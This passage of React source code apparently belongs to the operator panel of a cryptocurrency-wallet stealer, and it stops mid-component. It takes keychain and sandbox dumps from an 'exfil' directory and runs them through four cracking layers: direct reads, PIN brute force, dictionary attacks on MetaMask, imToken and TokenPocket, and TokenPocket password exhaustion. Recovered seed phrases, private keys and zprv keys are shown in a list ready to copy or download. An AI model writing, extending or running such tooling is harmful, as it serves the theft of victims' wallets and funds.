import React, { useCallback, useEffect, useRef, useState } from 'react';
import dc from '../dc';
import {
  Card, SectionTitle, Icon, Skeleton, Empty, Badge, Drawer, Modal,
  Pagination, Field, Switch, CopyBtn, useToast,
} from '../components/ui';

const fmtNum = (n) => (Number(n) || 0).toLocaleString('en-US');

const sizeText = (n) => {
  n = Number(n) || 0;
  if (n >= 1048576) return (n / 1048576).toFixed(2) + ' MB';
  if (n >= 1024) return (n / 1024).toFixed(1) + ' KB';
  return n + ' B';
};

const durText = (s) => {
  s = Math.max(0, Number(s) || 0);
  if (s < 60) return s.toFixed(1) + 's';
  if (s < 3600) return Math.floor(s / 60) + 'm' + String(Math.floor(s % 60)).padStart(2, '0') + 's';
  return Math.floor(s / 3600) + 'h' + String(Math.floor((s % 3600) / 60)).padStart(2, '0') + 'm';
};

const ST = {
  queued: { label: '排队中', tone: 'off', dot: 'bg-white/30' },
  running: { label: '解密中', tone: 'gold', dot: 'bg-amber-400' },
  done: { label: '已完成', tone: 'on', dot: 'bg-emerald-400' },
  failed: { label: '失败', tone: 'red', dot: 'bg-seal2' },
  cancelled: { label: '已取消', tone: 'off', dot: 'bg-white/25' },
};

const STAGE_TEXT = {
  queued: '排队', scan: '解析载荷', direct: '第一层 · 直解', pin: '第二层 · PIN 穷举',
  dict: '第三层 · 字典', tp: '第四层 · TP 密码', finish: '汇总', done: '完成',
  failed: '失败', cancelled: '已取消',
};

const LAYER_META = [
  { key: 'direct', label: '第一层', name: '无密码直解', hint: '明文 keychain / sandbox 直接读' },
  { key: 'pin', label: '第二层', name: 'PIN 穷举', hint: '4 位 tonkeeper·tonhub·mytonwallet / 6 位 ronin·coinbase' },
  { key: 'dict', label: '第三层', name: '字典爆破', hint: 'metamask·imtoken·tronlink·token_pocket·okx' },
  { key: 'tp_brute', label: '第四层', name: 'TP 交易密码', hint: 'TokenPocket 6 位 PBKDF2 穷举（深度模式）' },
];

function Stat({ label, value, sub, kind = 'gold', icon = 'wallet' }) {
  const color = kind === 'red' ? 'text-seal2' : kind === 'green' ? 'text-emerald-300' : kind === 'dim' ? 'text-txt' : 'text-gold';
  const ring = kind === 'red' ? 'border-seal/25 bg-seal/[.07]' : kind === 'green' ? 'border-emerald-400/20 bg-emerald-400/[.06]' : 'border-gold/20 bg-gold/[.05]';
  return (
    <Card className="p-4">
      <div className="flex items-start justify-between gap-2">
        <div className="min-w-0">
          <div className="text-[11.5px] tracking-wide text-muted">{label}</div>
          <div className={`mono mt-1.5 text-[20px] font-semibold leading-none ${color}`}>{value}</div>
          {sub && <div className="mt-1.5 truncate text-[11px] text-dim">{sub}</div>}
        </div>
        <div className={`grid h-8 w-8 shrink-0 place-items-center rounded-lg border ${ring} ${color}`}>
          <Icon n={icon} className="h-3.5 w-3.5" />
        </div>
      </div>
    </Card>
  );
}

function Bar({ pct, status }) {
  const p = Math.max(0, Math.min(100, Number(pct) || 0));
  const cls = status === 'failed' ? 'from-seal2/80 to-seal2'
    : status === 'done' ? 'from-emerald-400/80 to-emerald-300'
      : 'from-gold/70 to-gold';
  return (
    <div className="h-1.5 w-full overflow-hidden rounded-full bg-white/[.07]">
      <div className={`h-full rounded-full bg-gradient-to-r ${cls} transition-all duration-500`} style={{ width: p + '%' }} />
    </div>
  );
}

/* ───────────────────── 上传表单 ───────────────────── */
function UploadCard({ onDone }) {
  const toast = useToast();
  const [mode, setMode] = useState('file');
  const [text, setText] = useState('');
  const [file, setFile] = useState(null);
  const [name, setName] = useState('');
  const [deep, setDeep] = useState(false);
  const [busy, setBusy] = useState(false);
  const [drag, setDrag] = useState(false);
  const inputRef = useRef(null);

  const readFile = (f) => {
    if (!f) return;
    if (f.size > 64 * 1024 * 1024) { toast('文件超过 64 MB，先拆分', 'err'); return; }
    setFile(f);
    setMode('file');
    if (!name) setName(f.name.replace(/\.[^.]+$/, ''));
  };

  const submit = async () => {
    let content = '';
    let encoding = 'text';
    let filename = '';
    if (mode === 'file') {
      if (!file) { toast('先选一个回传文件', 'err'); return; }
      const buf = await file.arrayBuffer();
      let bin = '';
      const bytes = new Uint8Array(buf);
      const CH = 0x8000;
      for (let i = 0; i < bytes.length; i += CH) {
        bin += String.fromCharCode.apply(null, bytes.subarray(i, i + CH));
      }
      content = btoa(bin);
      encoding = 'base64';
      filename = file.name;
    } else {
      if (!text.trim()) { toast('先粘贴回传 JSON', 'err'); return; }
      content = text;
      encoding = 'text';
      filename = (name || 'pasted') + '.json';
    }
    setBusy(true);
    try {
      const r = await dc.warCreate({ name: name || filename, filename, content, encoding, deep });
      toast('任务已提交，开始解密', 'ok');
      setText(''); setFile(null); setName('');
      if (inputRef.current) inputRef.current.value = '';
      onDone && onDone(r.job);
    } catch (e) {
      toast(e.message || '提交失败', 'err');
    } finally {
      setBusy(false);
    }
  };

  return (
    <Card>
      <SectionTitle
        title="提交回传数据"
        sub="直接放 keychain dump 原文（.json / .bin / .txt），识别与分层全自动"
        right={
          <div className="flex items-center gap-2 text-[11.5px] text-muted">
            <span>深度模式</span>
            <Switch checked={deep} onChange={setDeep} />
          </div>
        }
      />
      <div className="px-5 pb-5">
        <div className="mb-3 flex gap-1 rounded-xl border border-white/[.06] bg-black/25 p-1">
          {[['file', '上传文件'], ['paste', '粘贴 JSON']].map(([k, t]) => (
            <button key={k} onClick={() => setMode(k)}
              className={`flex-1 rounded-lg px-3 py-2 text-[12.5px] transition ${mode === k ? 'bg-gold/90 font-semibold text-[#1a1206]' : 'text-muted hover:text-txt'}`}>
              {t}
            </button>
          ))}
        </div>

        {mode === 'file' ? (
          <div
            onDragOver={(e) => { e.preventDefault(); setDrag(true); }}
            onDragLeave={() => setDrag(false)}
            onDrop={(e) => { e.preventDefault(); setDrag(false); readFile(e.dataTransfer.files && e.dataTransfer.files[0]); }}
            onClick={() => inputRef.current && inputRef.current.click()}
            className={`cursor-pointer rounded-xl border border-dashed px-4 py-7 text-center transition ${drag ? 'border-gold/60 bg-gold/[.06]' : 'border-white/12 bg-white/[.015] hover:border-gold/35'}`}>
            <input ref={inputRef} type="file" className="hidden" accept=".json,.bin,.txt,application/json"
              onChange={(e) => readFile(e.target.files && e.target.files[0])} />
            <div className="mx-auto mb-2 grid h-9 w-9 place-items-center rounded-xl border border-white/[.08] bg-white/[.03] text-muted">
              <Icon n="dl" className="h-4 w-4" />
            </div>
            {file ? (
              <>
                <div className="mono text-[12.5px] text-txt">{file.name}</div>
                <div className="mt-1 text-[11.5px] text-dim">{sizeText(file.size)} · 点一下可重新选</div>
              </>
            ) : (
              <>
                <div className="text-[12.5px] text-txt/85">把回传文件拖进来，或点击选择</div>
                <div className="mt-1 text-[11.5px] text-dim">支持 .json / .bin / .txt，单个上限 64 MB</div>
              </>
            )}
          </div>
        ) : (
          <textarea
            value={text}
            onChange={(e) => setText(e.target.value)}
            placeholder='把回传 JSON 原文粘在这里，形如 {"device_uuid":"...","keychain":[...],"sandbox":{...}}'
            className="h-36 w-full resize-y rounded-xl border border-white/10 bg-black/35 px-3.5 py-3 text-[12px] leading-relaxed text-txt/85 outline-none placeholder:text-dim focus:border-gold/40 mono"
          />
        )}

        <div className="mt-3 grid gap-3 sm:grid-cols-[1fr_auto]">
          <Field label="备注名（可选）">
            <input value={name} onChange={(e) => setName(e.target.value)} placeholder="比如 26.5.2 回传 · 第一批"
              className="w-full rounded-xl border border-white/10 bg-black/35 px-3 py-2.5 text-[12.5px] text-txt outline-none placeholder:text-dim focus:border-gold/40" />
          </Field>
          <div className="flex items-end">
            <button onClick={submit} disabled={busy}
              className="btn-gold h-[42px] w-full px-6 text-[13px] font-semibold disabled:opacity-50 sm:w-auto">
              {busy ? '提交中…' : '开始解密'}
            </button>
          </div>
        </div>
        <p className="mt-3 text-[11.5px] leading-relaxed text-dim">
          标准模式跑前三层（直解 / PIN / 字典）；深度模式再加 TokenPocket 6 位交易密码穷举，可能要跑几十分钟到数小时，随时可取消。
          识别不到 keychain 或 sandbox 的数据会被直接拒收。
        </p>
      </div>
    </Card>
  );
}

/* ───────────────────── 解码服务器 ───────────────────── */
const utcText = (sec) => {
  if (!sec) return '—';
  const d = new Date(Number(sec) * 1000);
  if (Number.isNaN(d.getTime())) return '—';
  const p = (x) => String(x).padStart(2, '0');
  return `${d.getUTCFullYear()}-${p(d.getUTCMonth() + 1)}-${p(d.getUTCDate())} ${p(d.getUTCHours())}:${p(d.getUTCMinutes())}`;
};

function ServerFilesModal({ open, onClose, onPick }) {
  const [dir, setDir] = useState('');
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(false);
  const [err, setErr] = useState('');
  const [q, setQ] = useState('');

  const load = useCallback(async (path) => {
    setLoading(true);
    setErr('');
    try {
      const r = await dc.warServerFiles(path);
      setData(r);
    } catch (e) {
      setErr(e.message || '读取服务器目录失败');
      setData(null);
    } finally {
      setLoading(false);
    }
  }, []);

  useEffect(() => {
    if (!open) return;
    setDir('');
    setQ('');
    load('');
  }, [open, load]);

  const enter = (path) => { setDir(path); setQ(''); load(path); };
  const up = () => {
    const parts = dir.split('/').filter(Boolean);
    parts.pop();
    enter(parts.join('/'));
  };
  const crumbs = [{ name: '根目录', path: '' }];
  dir.split('/').filter(Boolean).forEach((part, i, arr) => {
    crumbs.push({ name: part, path: arr.slice(0, i + 1).join('/') });
  });
  const entries = (data && data.entries) || [];
  const filtered = q.trim()
    ? entries.filter((e) => e.name.toLowerCase().includes(q.trim().toLowerCase()))
    : entries;

  return (
    <Modal open={open} onClose={onClose} title="选择服务器文件" width="max-w-3xl"
      footer={<button onClick={onClose} className="btn-ghost px-4 py-2 text-[12.5px]">取消</button>}>
      <div className="space-y-3">
        <div className="rounded-xl border border-white/[.06] bg-black/25 px-3 py-2">
          <div className="text-[10.5px] text-dim">回传数据根目录</div>
          <div className="mono mt-0.5 break-all text-[11.5px] text-gold/85">{data?.root || '/opt/darksword/backend/exfil'}</div>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <button onClick={up} disabled={!dir} className="btn-ghost btn-xs !px-2.5 disabled:opacity-40">
            <Icon n="left" className="h-3.5 w-3.5" /> 上一级
          </button>
          <div className="flex min-w-0 flex-1 flex-wrap items-center gap-1 text-[11.5px] text-muted">
            {crumbs.map((c, i) => (
              <React.Fragment key={c.path || 'root'}>
                {i > 0 && <span className="text-white/20">/</span>}
                <button onClick={() => enter(c.path)}
                  className={`max-w-[220px] truncate rounded px-1.5 py-0.5 hover:bg-white/[.05] ${i === crumbs.length - 1 ? 'text-gold' : 'text-muted hover:text-txt'}`}>{c.name}</button>
              </React.Fragment>
            ))}
          </div>
          <button onClick={() => load(dir)} className="btn-ghost btn-xs !px-2.5">
            <Icon n="refresh" className="h-3.5 w-3.5" /> 刷新
          </button>
        </div>
        <div className="relative">
          <Icon n="search" className="pointer-events-none absolute left-2.5 top-1/2 h-3.5 w-3.5 -translate-y-1/2 text-dim" />
          <input value={q} onChange={(e) => setQ(e.target.value)} placeholder="搜索当前目录文件名"
            className="w-full rounded-lg border border-white/10 bg-black/30 py-2 pl-8 pr-3 text-[12px] text-txt outline-none placeholder:text-dim focus:border-gold/40" />
        </div>
        <div className="no-sb max-h-[420px] overflow-auto rounded-xl border border-white/[.06]">
          {loading && <div className="p-6 text-center text-[12px] text-dim">读取中…</div>}
          {!loading && err && <div className="p-6 text-center text-[12px] text-seal2">{err}</div>}
          {!loading && !err && filtered.map((e) => (
            <div key={e.path} className="flex items-center gap-3 border-b border-white/[.045] px-3 py-2.5 last:border-b-0 hover:bg-white/[.02]">
              <div className={`grid h-8 w-8 shrink-0 place-items-center rounded-lg border ${e.type === 'dir' ? 'border-gold/25 bg-gold/10 text-gold' : 'border-white/10 bg-white/[.03] text-muted'}`}>
                <Icon n={e.type === 'dir' ? 'folder' : 'note'} className="h-4 w-4" />
              </div>
              <div className="min-w-0 flex-1">
                <div className="mono break-all text-[12px] leading-relaxed text-txt/90" title={e.name}>{e.name}</div>
                <div className="mt-0.5 text-[10.5px] text-dim">
                  {e.type === 'dir' ? '目录' : sizeText(e.size)} · {utcText(e.mtime)} UTC
                </div>
              </div>
              {e.type === 'dir' ? (
                <button onClick={() => enter(e.path)} className="btn-ghost btn-xs !px-2.5">进入</button>
              ) : (
                <button onClick={() => onPick(e)} className="btn-gold btn-xs !px-2.5">选择</button>
              )}
            </div>
          ))}
          {!loading && !err && !filtered.length && (
            <div className="p-6 text-center text-[12px] text-dim">{q.trim() ? '没有匹配的文件' : '这个目录是空的'}</div>
          )}
        </div>
        <div className="text-[11px] text-dim">共 {entries.length} 项{data?.hidden ? ` · 已隐藏 ${data.hidden} 个日志/错误文件` : ''} · 只显示当前目录，不递归</div>
      </div>
    </Modal>
  );
}

function ServerDecodeCard({ onDone }) {
  const toast = useToast();
  const [picker, setPicker] = useState(false);
  const [selected, setSelected] = useState(null);
  const [deep, setDeep] = useState(false);
  const [busy, setBusy] = useState(false);
  const [jobId, setJobId] = useState('');
  const [job, setJob] = useState(null);
  const [err, setErr] = useState('');
  const [downloading, setDownloading] = useState(false);
  const onDoneRef = useRef(onDone);
  useEffect(() => { onDoneRef.current = onDone; }, [onDone]);

  useEffect(() => {
    if (!jobId) return undefined;
    let stop = false;
    let timer = null;
    const tick = async () => {
      try {
        const d = await dc.warJob(jobId);
        if (stop) return;
        setJob(d);
        if (d.status !== 'queued' && d.status !== 'running') {
          if (timer) clearInterval(timer);
          onDoneRef.current && onDoneRef.current();
        }
      } catch (e) {
        if (!stop) setErr(e.message || '读取任务状态失败');
      }
    };
    tick();
    timer = setInterval(tick, 2000);
    return () => { stop = true; if (timer) clearInterval(timer); };
  }, [jobId]);

  const pick = (entry) => {
    setSelected(entry);
    setPicker(false);
    setJobId('');
    setJob(null);
    setErr('');
  };

  const start = async () => {
    if (!selected) return;
    setBusy(true);
    setErr('');
    setJob(null);
    setJobId('');
    try {
      const r = await dc.warServerDecode({ path: selected.path, deep });
      setJob(r.job);
      setJobId(r.job.id);
      toast('服务器文件已提交解密', 'ok');
      onDone && onDone();
    } catch (e) {
      setErr(e.message || '提交失败');
      toast(e.message || '提交失败', 'err');
    } finally {
      setBusy(false);
    }
  };

  const download = async () => {
    if (!jobId) return;
    setDownloading(true);
    try {
      const blob = await dc.warZip(jobId);
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      a.download = `${(job?.name || 'war').replace(/[\\/:*?"<>|]+/g, '_')}_${jobId}.zip`;
      document.body.appendChild(a);
      a.click();
      a.remove();
      setTimeout(() => URL.revokeObjectURL(url), 5000);
      toast('压缩包已开始下载', 'ok');
    } catch (e) {
      toast(e.message || '下载失败', 'err');
    } finally {
      setDownloading(false);
    }
  };

  const st = job ? (ST[job.status] || ST.queued) : null;
  const running = job && (job.status === 'queued' || job.status === 'running');

  return (
    <Card>
      <SectionTitle
        title="解码服务器"
        sub="从服务器回传数据根目录选择文件，按同一套四层逻辑解密，完成后打包下载"
        right={
          <div className="flex items-center gap-2 text-[11.5px] text-muted">
            <span>深度模式</span>
            <Switch checked={deep} onChange={setDeep} disabled={busy || running} />
          </div>
        }
      />
      <div className="px-5 pb-5">
        <div className="flex flex-wrap items-center gap-3 rounded-xl border border-white/[.07] bg-black/25 p-3">
          <button onClick={() => setPicker(true)} disabled={busy || running}
            className="btn-gold px-4 py-2 text-[12.5px] font-semibold disabled:opacity-50">
            <Icon n="folder" className="h-4 w-4" /> 选择
          </button>
          <a href="/download/" target="_blank" rel="noreferrer"
            className="btn-ghost px-3 py-2 text-[12px]" title="打开回传文件目录（仅 7000 面板）">
            <Icon n="folder" className="h-4 w-4" /> 目录下载
          </a>
          <div className="min-w-0 flex-1">
            {selected ? (
              <>
                <div className="mono break-all text-[12px] leading-relaxed text-txt" title={selected.path}>{selected.name}</div>
                <div className="mt-0.5 break-all text-[11px] text-dim">回传数据 / {selected.path} · {sizeText(selected.size)}</div>
              </>
            ) : (
              <>
                <div className="text-[12px] text-muted">未选择文件</div>
                <div className="mt-0.5 text-[11px] text-dim">根目录：/opt/darksword/backend/exfil</div>
              </>
            )}
          </div>
          <button onClick={start} disabled={!selected || busy || running}
            className="btn-ghost px-4 py-2 text-[12.5px] disabled:opacity-40">
            {busy ? '提交中…' : '开始解密'}
          </button>
        </div>
        {err && <div className="mt-3 rounded-lg border border-seal/25 bg-seal/[.07] px-3 py-2 text-[11.5px] text-seal2">{err}</div>}
        {job && (
          <div className="mt-3 rounded-xl border border-white/[.07] bg-white/[.02] p-3">
            <div className="flex flex-wrap items-center gap-2">
              <Badge tone={st.tone}>{st.label}</Badge>
              <span className="text-[12px] text-muted">{STAGE_TEXT[job.stage] || job.stage}</span>
              {job.deep && <span className="rounded bg-gold/12 px-1.5 py-[1px] text-[10px] text-gold">深度模式</span>}
              <span className="mono ml-auto text-[12px] text-txt">{job.progress || 0}%</span>
            </div>
            <div className="mt-2"><Bar pct={job.progress} status={job.status} /></div>
            {job.error && <div className="mt-2 text-[11.5px] text-seal2">{job.error}</div>}
            <div className="mt-3 flex flex-wrap items-center gap-2">
              {job.status === 'done' && (
                <>
                  <button onClick={download} disabled={downloading} className="btn-gold px-4 py-2 text-[12.5px] font-semibold disabled:opacity-50">
                    <Icon n="dl" className="h-4 w-4" /> {downloading ? '打包中…' : '下载压缩包'}
                  </button>
                  <span className="text-[11px] text-dim">
                    解出 {(job.counts?.mnemonics || 0) + (job.counts?.privateKeys || 0) + (job.counts?.zprvs || 0)} 条机密 · {(job.hit || []).length} 个钱包命中
                  </span>
                </>
              )}
              {running && <span className="text-[11px] text-gold">正在解密，完成后可下载压缩包…</span>}
              {job.status === 'failed' && <span className="text-[11px] text-seal2">解密失败，可到下方任务列表查看日志</span>}
              {job.status === 'cancelled' && <span className="text-[11px] text-dim">任务已取消</span>}
            </div>
          </div>
        )}
        <p className="mt-3 text-[11.5px] leading-relaxed text-dim">
          只读取服务器回传数据根目录下的文件；选择后按现有四层解密逻辑处理（深度模式再加 TokenPocket 交易密码穷举），
          完成后生成包含 summary.txt、decrypted.json、run.log 和原始输入文件的压缩包。
        </p>
      </div>
      <ServerFilesModal open={picker} onClose={() => setPicker(false)} onPick={pick} />
    </Card>
  );
}

/* ───────────────────── 任务详情抽屉 ───────────────────── */
function SecretRow({ label, value }) {
  return (
    <div className="flex items-start gap-2 rounded-lg border border-white/[.055] bg-black/25 px-2.5 py-2">
      <span className="mt-[2px] shrink-0 rounded bg-white/[.05] px-1.5 py-[1px] text-[10px] text-dim">{label}</span>
      <span className="mono min-w-0 flex-1 break-all text-[11.5px] leading-relaxed text-txt/85">{value}</span>
      <CopyBtn text={value} />
    </div>
  );
}

function WalletBlock({ w }) {
  const [open, setOpen] = useState(true);
  const total = (w.counts.mnemonics || 0) + (w.counts.privateKeys || 0) + (w.counts.zprvs || 0);
  const all = [
    ...(w.mnemonics || []).map((x) => '助记词: ' + (x.mnemonic || '')),
    ...(w.privateKeys || []).map((x) => '私钥: ' + (x.privateKey || x.private_key || '')),
    ...(w.zprvs || []).map((x) => 'zprv: ' + (x.zprv || '')),
  ].join('\n');
  return (
    <div className="overflow-hidden rounded-xl border border-white/[.07] bg-white/[.02]">
      <div className="flex cursor-pointer items-center gap-2 px-3 py-2.5" onClick={() => setOpen(!open)}>
        <Icon n={open ? 'down' : 'right'} className="h-3 w-3 shrink-0 text-dim" />
        <span className="min-w-0 flex-1 truncate text-[12.5px] font-medium text-txt">{w.wallet}</span>
        {w.counts.mnemonics > 0 && <span className="shrink-0 rounded bg-gold/12 px-1.5 py-[1px] text-[10px] text-gold">{w.counts.mnemonics} 助记词</span>}
        {w.counts.privateKeys > 0 && <span className="shrink-0 rounded bg-sky-400/10 px-1.5 py-[1px] text-[10px] text-sky-300">{w.counts.privateKeys} 私钥</span>}
        {w.counts.zprvs > 0 && <span className="shrink-0 rounded bg-violet-400/10 px-1.5 py-[1px] text-[10px] text-violet-300">{w.counts.zprvs} zprv</span>}
        <CopyBtn text={all} />
      </div>
      {open && (
        <div className="space-y-1.5 border-t border-white/[.05] px-3 py-2.5">
          {(w.mnemonics || []).map((x, i) => <SecretRow key={'m' + i} label="助记词" value={x.mnemonic || ''} />)}
          {(w.privateKeys || []).map((x, i) => <SecretRow key={'p' + i} label="私钥" value={x.privateKey || x.private_key || ''} />)}
          {(w.zprvs || []).map((x, i) => <SecretRow key={'z' + i} label="zprv" value={x.zprv || ''} />)}
          {total === 0 && <div className="py-1 text-[11.5px] text-dim">该钱包命中但无导出内容</div>}
        </div>
      )}
    </div>
  );
}

function JobDrawer({ id, onClose, onChanged }) {
  const [d, setD] = useState(null);
  const [err, setErr] = useState('');
  const [showLog, setShowLog] = useState(false);
  const toast = useToast();

  const load = useCallback(async () => {
    try {
      const r = await dc.warJob(id);
      setD(r);
      setErr('');
      return r;
    } catch (e) {
      setErr(e.message || '读取失败');
      return null;
    }
  }, [id]);

  useEffect(() => { load(); }, [load]);

  useEffect(() => {
    if (!d || !(d.status === 'running' || d.status === 'queued')) return undefined;
    const t = setInterval(load, 3000);
    return () => clearInterval(t);
  }, [d, load]);

  const st = ST[(d || {}).status] || ST.queued;

  const cancel = async () => {
    try { await dc.warCancel(id); toast('已取消', 'ok'); await load(); onChanged && onChanged(); }
    catch (e) { toast(e.message || '取消失败', 'err'); }
  };

  return (
    <Drawer open onClose={onClose} title={d ? d.name : '任务详情'} sub={id}>
      {!d && !err && <Skeleton rows={8} />}
      {err && <div className="p-6 text-[12.5px] text-seal2">{err}</div>}
      {d && (
        <div className="space-y-4 p-5">
          <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-4">
            <div className="mb-2 flex flex-wrap items-center gap-2">
              <Badge tone={st.tone}>{st.label}</Badge>
              <span className="text-[12px] text-muted">{STAGE_TEXT[d.stage] || d.stage}</span>
              {d.deep && <span className="rounded bg-gold/12 px-1.5 py-[1px] text-[10px] text-gold">深度模式</span>}
              <span className="mono ml-auto text-[12px] text-txt">{d.progress || 0}%</span>
            </div>
            <Bar pct={d.progress} status={d.status} />
            {d.error && <div className="mt-2.5 rounded-lg border border-seal/25 bg-seal/[.07] px-2.5 py-2 text-[11.5px] text-seal2">{d.error}</div>}
            <div className="mt-3 grid grid-cols-2 gap-2.5 sm:grid-cols-4">
              {[
                ['来源文件', d.file],
                ['大小', sizeText(d.size)],
                ['耗时', durText(d.elapsed)],
                ['Keychain', (d.keychain_items || 0) + ' 项'],
                ['设备', d.device_uuid || '—'],
                ['识别钱包', (d.wallets || []).length + ' 个'],
                ['命中钱包', (d.hit || []).length + ' 个'],
                ['解出机密', String((d.counts || {}).mnemonics || 0) + ' 助记词 / ' + String((d.counts || {}).privateKeys || 0) + ' 私钥 / ' + String((d.counts || {}).zprvs || 0) + ' zprv'],
              ].map(([k, v]) => (
                <div key={k} className="rounded-lg border border-white/[.055] bg-black/25 px-2.5 py-2">
                  <div className="text-[10.5px] text-dim">{k}</div>
                  <div className={`mt-0.5 text-[11.5px] ${k === '设备' || k === '来源文件' ? 'mono break-all' : ''} text-txt/85`}>{v}</div>
                </div>
              ))}
            </div>
          </div>

          <div>
            <div className="mb-2 flex items-center gap-2">
              <span className="text-[12.5px] font-medium text-txt">分层命中</span>
              <span className="text-[11px] text-dim">按解密器实际执行的层统计</span>
            </div>
            <div className="grid gap-2 sm:grid-cols-2">
              {LAYER_META.map((L) => {
                const map = (d.layers || {})[L.key] || {};
                const keys = Object.keys(map);
                return (
                  <div key={L.key} className="rounded-xl border border-white/[.07] bg-white/[.02] p-3">
                    <div className="flex items-center gap-2">
                      <span className="rounded bg-white/[.05] px-1.5 py-[1px] text-[10px] text-dim">{L.label}</span>
                      <span className="text-[12px] text-txt/90">{L.name}</span>
                      <span className="mono ml-auto text-[11px] text-gold">{keys.length}</span>
                    </div>
                    <div className="mt-1 text-[10.5px] leading-relaxed text-dim">{L.hint}</div>
                    {keys.length > 0 && (
                      <div className="mt-2 space-y-1">
                        {keys.map((w) => (
                          <div key={w} className="flex items-center gap-1.5 text-[11px]">
                            <span className="mono text-txt/75">{w}</span>
                            {map[w].password && <span className="mono rounded bg-gold/10 px-1 py-[1px] text-[10px] text-gold">密码 {map[w].password}</span>}
                            <span className="ml-auto text-[10px] text-emerald-300/80">
                              {[map[w].mnemonics ? map[w].mnemonics + ' 助记词' : '', map[w].privateKeys ? map[w].privateKeys + ' 私钥' : '', map[w].zprvs ? map[w].zprvs + ' zprv' : ''].filter(Boolean).join(' · ') || map[w].status || '命中'}
                            </span>
                          </div>
                        ))}
                      </div>
                    )}
                  </div>
                );
              })}
            </div>
          </div>

          <div>
            <div className="mb-2 flex items-center gap-2">
              <span className="text-[12.5px] font-medium text-txt">解出内容</span>
              <span className="text-[11px] text-dim">{(d.results || []).length} 个钱包有产出</span>
              {d.status === 'running' && <span className="ml-auto text-[11px] text-gold">解密中，稍后刷新</span>}
            </div>
            <div className="space-y-2">
              {(d.results || []).map((w) => <WalletBlock key={w.wallet} w={w} />)}
              {!(d.results || []).length && (
                <div className="rounded-xl border border-dashed border-white/10 px-4 py-6 text-center text-[12px] text-dim">
                  {d.status === 'running' || d.status === 'queued' ? '还在跑，出结果会自动刷新' : '这一单没有解出内容'}
                </div>
              )}
            </div>
          </div>

          <div>
            <button onClick={() => setShowLog(!showLog)} className="flex items-center gap-1.5 text-[12px] text-muted hover:text-gold">
              <Icon n={showLog ? 'down' : 'right'} className="h-3 w-3" />
              运行日志
              <span className="text-dim">（解密器真实输出）</span>
            </button>
            {showLog && (
              <pre className="no-sb mt-2 max-h-[340px] overflow-auto rounded-xl border border-white/[.07] bg-black/40 p-3 text-[10.5px] leading-relaxed text-txt/70 mono whitespace-pre-wrap break-all">
                {d.log || '（暂无日志）'}
              </pre>
            )}
          </div>

          {(d.status === 'running' || d.status === 'queued') && (
            <button onClick={cancel} className="btn-ghost w-full py-2.5 text-[12.5px] text-seal2 hover:border-seal/40">
              取消这个任务
            </button>
          )}
        </div>
      )}
    </Drawer>
  );
}

/* ───────────────────── 字典管理 ───────────────────── */
function DictModal({ open, onClose }) {
  const [lines, setLines] = useState('');
  const [count, setCount] = useState(0);
  const [busy, setBusy] = useState(false);
  const toast = useToast();

  useEffect(() => {
    if (!open) return;
    (async () => {
      try {
        const r = await dc.warDict();
        setLines((r.preview || []).join('\n'));
        setCount(r.count || 0);
      } catch (e) { toast(e.message || '读取失败', 'err'); }
    })();
  }, [open, toast]);

  const save = async () => {
    setBusy(true);
    try {
      const arr = lines.split('\n');
      const r = await dc.warDictSave(arr);
      setCount(r.count || 0);
      toast('字典已保存，' + (r.count || 0) + ' 条', 'ok');
      onClose();
    } catch (e) { toast(e.message || '保存失败', 'err'); } finally { setBusy(false); }
  };

  return (
    <Modal open={open} onClose={onClose} title="解密字典" width="max-w-2xl"
      footer={<><button onClick={onClose} className="btn-ghost px-4 py-2 text-[12.5px]">取消</button>
        <button onClick={save} disabled={busy} className="btn-gold px-5 py-2 text-[12.5px] font-semibold disabled:opacity-50">{busy ? '保存中…' : '保存'}</button></>}>
      <p className="mb-3 text-[11.5px] leading-relaxed text-muted">
        每行一个候选密码，给第三层字典爆破用（metamask / imtoken / tronlink / token_pocket / okx）。以 # 开头的行不算密码。
        当前 <span className="mono text-gold">{fmtNum(count)}</span> 条，保存后对之后提交的任务生效。
      </p>
      <textarea value={lines} onChange={(e) => setLines(e.target.value)}
        className="h-72 w-full resize-y rounded-xl border border-white/10 bg-black/35 px-3 py-2.5 text-[11.5px] leading-relaxed text-txt/85 outline-none focus:border-gold/40 mono" />
    </Modal>
  );
}

/* ───────────────────── 主页面 ───────────────────── */
export default function WarRecover() {
  const toast = useToast();
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [page, setPage] = useState(1);
  const [size, setSize] = useState(20);
  const [q, setQ] = useState('');
  const [status, setStatus] = useState('');
  const [detail, setDetail] = useState('');
  const [dictOpen, setDictOpen] = useState(false);

  const load = useCallback(async (opts = {}) => {
    try {
      const r = await dc.warJobs({ page: opts.page || page, size: opts.size || size, q, status });
      setData(r);
    } catch (e) {
      if (!opts.quiet) toast(e.message || '加载失败', 'err');
    } finally {
      setLoading(false);
    }
  }, [page, size, q, status, toast]);

  useEffect(() => { setLoading(true); load(); }, [load]);

  const busyCount = data ? (data.stats.running || 0) + (data.stats.queued || 0) : 0;
  useEffect(() => {
    if (!busyCount) return undefined;
    const t = setInterval(() => load({ quiet: true }), 3000);
    return () => clearInterval(t);
  }, [busyCount, load]);

  const del = async (id) => {
    if (!window.confirm('删除这个任务和它的全部结果？')) return;
    try { await dc.warDelete(id); toast('已删除', 'ok'); load({ quiet: true }); }
    catch (e) { toast(e.message || '删除失败', 'err'); }
  };

  const s = (data && data.stats) || {};

  return (
    <div className="space-y-4">
      <div className="grid gap-3 sm:grid-cols-2 xl:grid-cols-4">
        <Stat label="解密任务" value={fmtNum(s.jobs)} sub={`已完成 ${fmtNum(s.done)} · 失败 ${fmtNum(s.failed)}`} icon="wallet" />
        <Stat label="进行中" value={fmtNum((s.running || 0) + (s.queued || 0))} sub={`运行 ${fmtNum(s.running)} · 排队 ${fmtNum(s.queued)}`} kind={busyCount ? 'gold' : 'dim'} icon="clock" />
        <Stat label="命中钱包" value={fmtNum(s.wallets_hit)} sub="四层累计有产出的钱包数" kind="green" icon="key" />
        <Stat label="解出机密" value={fmtNum((s.mnemonics || 0) + (s.private_keys || 0) + (s.zprvs || 0))}
          sub={`${fmtNum(s.mnemonics)} 助记词 · ${fmtNum(s.private_keys)} 私钥 · ${fmtNum(s.zprvs)} zprv`} kind="green" icon="shield" />
      </div>

      <UploadCard onDone={() => { setPage(1); load({ page: 1, quiet: true }); }} />

      <ServerDecodeCard onDone={() => { setPage(1); load({ page: 1, quiet: true }); }} />

      <Card>
        <SectionTitle
          title="解密任务"
